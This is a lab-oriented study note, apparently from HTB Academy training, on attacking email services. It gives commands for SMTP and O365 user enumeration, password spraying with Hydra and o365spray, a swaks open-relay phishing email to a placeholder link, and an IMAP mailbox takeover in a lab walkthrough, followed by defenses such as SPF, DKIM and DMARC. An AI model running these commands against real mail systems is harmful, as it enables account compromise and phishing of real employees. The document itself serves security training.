---
tags:
  - cpts
  - common-services
  - smtp
  - imap
  - pop3
  - o365
  - email-security
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 📧 Email Services Attacks (SMTP/IMAP/POP3)

> [!ABSTRACT] Overview
> This document covers **exploitation techniques** against Email Services (SMTP/POP3/IMAP), focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. Email attacks can lead to **user enumeration, mail relay abuse, credential harvesting, and email-based social engineering**.
> 
> > *"A mail server handles and delivers email over a network, usually over the Internet. Email servers are complex and usually require us to enumerate multiple servers, ports, and services. Most companies today have their email services in the cloud with services such as Microsoft 365 or G-Suite."*

---

## 🏗️ SMTP Attack Methodology

> [!INFO] Attack Chain & Objectives
> **Attack Chain Overview:**
> ```text
> Service Discovery → User Enumeration → Mail Relay Testing → Credential Attacks → Social Engineering
> ```
> 
> **Key Attack Objectives:**
> - **User enumeration** via SMTP commands (VRFY, EXPN, RCPT TO).
> - **Mail relay abuse** for spam/phishing campaigns.
> - **Credential harvesting** through SMTP/IMAP/POP3 authentication attacks.
> - **Information disclosure** via SMTP banners and EHLO responses.
> - **Social engineering** using email spoofing and open relays.

---

## 📍 Service Discovery & Enumeration

> [!EXAMPLE] MX Record & Port Enumeration
> **Identify Mail Servers via MX Records:**
> ```bash
> # Check MX records
> host -t MX inlanefreight.com
> # inlanefreight.com. 300 IN MX 10 mail1.inlanefreight.com.
> 
> # Get A record for the identified mail server
> host -t A mail1.inlanefreight.htb
> # mail1.inlanefreight.htb has address 10.129.14.128
> ```
> 
> **Comprehensive Port Scanning:**
> ```bash
> # Scan all email-related ports
> sudo nmap -Pn -sV -sC -p25,143,110,465,587,993,995 10.129.14.128
> ```

> [!CHECK] Email Service Ports Reference
> | Port | Protocol | Description |
> |---|---|---|
> | **25** | SMTP | Unencrypted / STARTTLS |
> | **110** | POP3 | Unencrypted |
> | **143** | IMAP4 | Unencrypted / STARTTLS |
> | **465** | SMTP | Implicit TLS (Encrypted) |
> | **587** | SMTP | Submission (STARTTLS) |
> | **993** | IMAP4 | Implicit TLS (Encrypted) |
> | **995** | POP3 | Implicit TLS (Encrypted) |

> [!INFO] Cloud vs. Custom Mail Servers
> - **Cloud Services:** `aspmx.l.google.com` (Google Workspace), `*.mail.protection.outlook.com` (Microsoft 365), `mx.zoho.com`.
> - **Custom Servers:** `mail1.company.com` (Self-hosted Postfix, Sendmail, Exchange). *Custom servers are much more likely to be vulnerable to misconfigurations like Open Relay or VRFY enumeration.*

---

## 👥 User Enumeration Attacks

> [!EXAMPLE] Manual SMTP Enumeration Commands
> **1. VRFY Command (Verify User):**
> ```text
> telnet 10.10.110.20 25
> VRFY root
> 252 2.0.0 root
> VRFY new-user
> 550 5.1.1 <new-user>: Recipient address rejected: User unknown
> ```
> 
> **2. EXPN Command (Expand Mailing List):**
> ```text
> EXPN support-team
> 250 2.0.0 carol@inlanefreight.htb
> 250 2.1.5 elisa@inlanefreight.htb
> ```
> 
> **3. RCPT TO Command (Recipient Verification):**
> ```text
> MAIL FROM:test@htb.com
> 250 2.1.0 Sender ok
> RCPT TO:john
> 250 2.1.5 john... Recipient ok
> ```

> [!EXAMPLE] Automated Enumeration Tools
> **smtp-user-enum:**
> ```bash
> smtp-user-enum -M RCPT -U userlist.txt -D inlanefreight.htb -t 10.129.203.7
> ```
> 
> **Nmap Scripts:**
> ```bash
> nmap -p25 --script smtp-enum-users --script-args smtp-enum-users.methods={VRFY,EXPN,RCPT} target_ip
> ```

---

## ☁️ Cloud Enumeration (Office 365)

> [!ATTENTION] O365 Enumeration & Spraying
> Traditional SMTP enumeration doesn't work on Microsoft 365. Instead, we use API-based tools like `o365spray` to validate domains, enumerate users, and spray passwords via the OAuth2 endpoint.

> [!EXAMPLE] O365 Domain Validation & User Enumeration
> ```bash
> # Validate if the domain uses O365
> python3 o365spray.py --validate --domain msplaintext.xyz
> # [VALID] The following domain is using O365: msplaintext.xyz
> 
> # Enumerate valid users
> python3 o365spray.py --enum -U users.txt --domain msplaintext.xyz
> # [VALID] lewen@msplaintext.xyz
> # [VALID] juurena@msplaintext.xyz
> ```

> [!EXAMPLE] O365 Password Spraying
> ```bash
> # Spray a single password against enumerated users (respects lockout policies)
> python3 o365spray.py --spray -U usersfound.txt -p 'March2022!' --count 1 --lockout 1 --domain msplaintext.xyz
> # [VALID] lewen@msplaintext.xyz:March2022!
> ```

---

## 📨 Protocol Specific Attacks: Open Mail Relay

> [!INFO] Understanding Open Relay
> An **Open Relay** is an SMTP server configured to allow unauthenticated users to send emails from *any* source to *any* destination. Attackers abuse this to send phishing emails that appear to originate from the legitimate company's domain, bypassing spam filters.

> [!EXAMPLE] Detecting & Exploiting Open Relay
> **Detection via Nmap:**
> ```bash
> nmap -p25 -Pn --script smtp-open-relay 10.10.11.213
> # |_smtp-open-relay: Server is an open relay (14/16 tests)
> ```
> 
> **Exploitation via Swaks (Phishing):**
> ```bash
> swaks --from notifications@inlanefreight.com \
>       --to employees@inlanefreight.com \
>       --header 'Subject: Urgent Company Notification' \
>       --body 'Please complete the following survey: http://phishing-link.com/' \
>       --server 10.10.11.213
> ```

---

## 🔐 Password Attacks (IMAP/POP3/SMTP)

> [!EXAMPLE] Hydra Password Spraying
> ```bash
> # POP3 Password Spray
> hydra -L users.txt -p 'Company01!' -f 10.10.110.20 pop3
> 
> # IMAP Password Spray
> hydra -L users.txt -p 'Spring2024!' imap://target_ip:143
> 
> # SMTP Brute Force
> hydra -l admin -P passwords.txt smtp://target_ip:25
> ```
> *⚠️ Note: Always check the lockout policy before spraying. Use `-f` to exit after the first valid pair is found.*

---

## 🎯 HTB Academy Lab Walkthroughs

> [!SUCCESS] Lab 1: SMTP User Enumeration
> **Task:** Find an available username for the domain `inlanefreight.htb` on target `10.129.203.12`.
> 
> **Solution:**
> ```bash
> smtp-user-enum -M RCPT -U users.list -D inlanefreight.htb -t 10.129.203.12
> ```
> **Output:** `10.129.203.12: marlin@inlanefreight.htb exists`
> **✅ Answer:** `marlin`

> [!SUCCESS] Lab 2: Email Access & Flag Extraction
> **Task:** Access `marlin`'s email account and submit the flag.
> 
> **Step 1: Crack/Brute Force Password (SMTP/POP3/IMAP)**
> ```bash
> hydra -l marlin@inlanefreight.htb -P /usr/share/wordlists/rockyou.txt smtp://10.129.203.12 -f
> # Result: password is 'poohbear'
> ```
> 
> **Step 2: Access Email via IMAP (Port 143)**
> ```text
> telnet 10.129.203.12 143
> 11 login "marlin@inlanefreight.htb" "poohbear"
> 11 OK LOGIN completed
> 
> 12 select "INBOX"
> 12 OK [READ-WRITE] SELECT completed
> 
> 13 FETCH 1 BODY[]
> # Output reveals email content...
> # "Hi admin, How can I change my password to something more secure? flag: HTB{...}"
> ```
> **✅ Answer:** `HTB{...}` *(Extract the exact flag from the email body)*

---

## 📋 Attack Checklist & Defense

> [!TODO] SMTP Attack Checklist
> **Discovery & Enumeration:**
> - [ ] Port scanning (25, 143, 110, 465, 587, 993, 995).
> - [ ] MX Record & Banner grabbing (Identify Cloud vs. On-Prem).
> - [ ] EHLO enumeration (Supported extensions & Auth mechanisms).
> 
> **Exploitation:**
> - [ ] User enumeration (VRFY, EXPN, RCPT TO, O365 API).
> - [ ] Open relay testing (Nmap script or manual telnet).
> - [ ] Credential attacks (Hydra, O365Spray).
> - [ ] Email spoofing & Phishing (Swaks).
> 
> **Post-Exploitation:**
> - [ ] IMAP/POP3 login to read sensitive emails.
> - [ ] Harvest contacts and internal infrastructure details from inbox.

> [!CHECK] Defense & Mitigation Strategies
> **SMTP Server Hardening:**
> - **Disable VRFY/EXPN:** Prevents trivial user enumeration.
> - **Restrict Relaying:** Only allow authenticated users or specific IP ranges to send external mail.
> - **Implement SMTP AUTH:** Require authentication for sending mail.
> 
> **Email Authentication (DNS Records):**
> - **SPF (Sender Policy Framework):** Specifies which IPs are allowed to send mail for the domain.
> - **DKIM (DomainKeys Identified Mail):** Cryptographically signs emails to prevent tampering.
> - **DMARC:** Tells receiving servers what to do if SPF/DKIM fails (quarantine/reject).
> 
> **Monitoring:**
> - Alert on high volumes of 5xx SMTP errors (enumeration/brute force).
> - Monitor for unauthorized relay attempts.

---

## 🔧 Tools & Resources

> [!INFO] Essential Email Service Toolkit
> | Tool | Purpose |
> |---|---|
> | `smtp-user-enum` | Automated VRFY/EXPN/RCPT enumeration. |
> | `swaks` | Swiss Army Knife for SMTP (testing, relay, spoofing). |
> | `o365spray` | Office 365 validation, user enum, and password spraying. |
> | `hydra` / `medusa` | Multi-protocol credential brute-forcing/spraying. |
> | `telnet` / `nc` | Manual IMAP/POP3/SMTP interaction. |
> | `nmap` | `smtp-enum-users`, `smtp-open-relay` scripts. |

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> - **Cloud vs. On-Prem:** Always check MX records first. Cloud providers (O365/G-Suite) require API-based tools like `o365spray`, while on-prem servers are vulnerable to legacy commands like `VRFY` and Open Relay.
> - **User Enumeration:** The `RCPT TO` method is the most reliable for on-prem SMTP servers, as `VRFY` and `EXPN` are frequently disabled.
> - **Open Relays:** A critical misconfiguration that allows attackers to bypass spam filters and send highly convincing internal phishing campaigns.
> - **Multi-Protocol Chains:** Finding a username via SMTP often leads to password spraying against IMAP/POP3 or OWA, granting access to sensitive internal communications and password reset links.
> - **Defense:** Properly configured SPF, DKIM, and DMARC records are essential to prevent attackers from spoofing the corporate domain.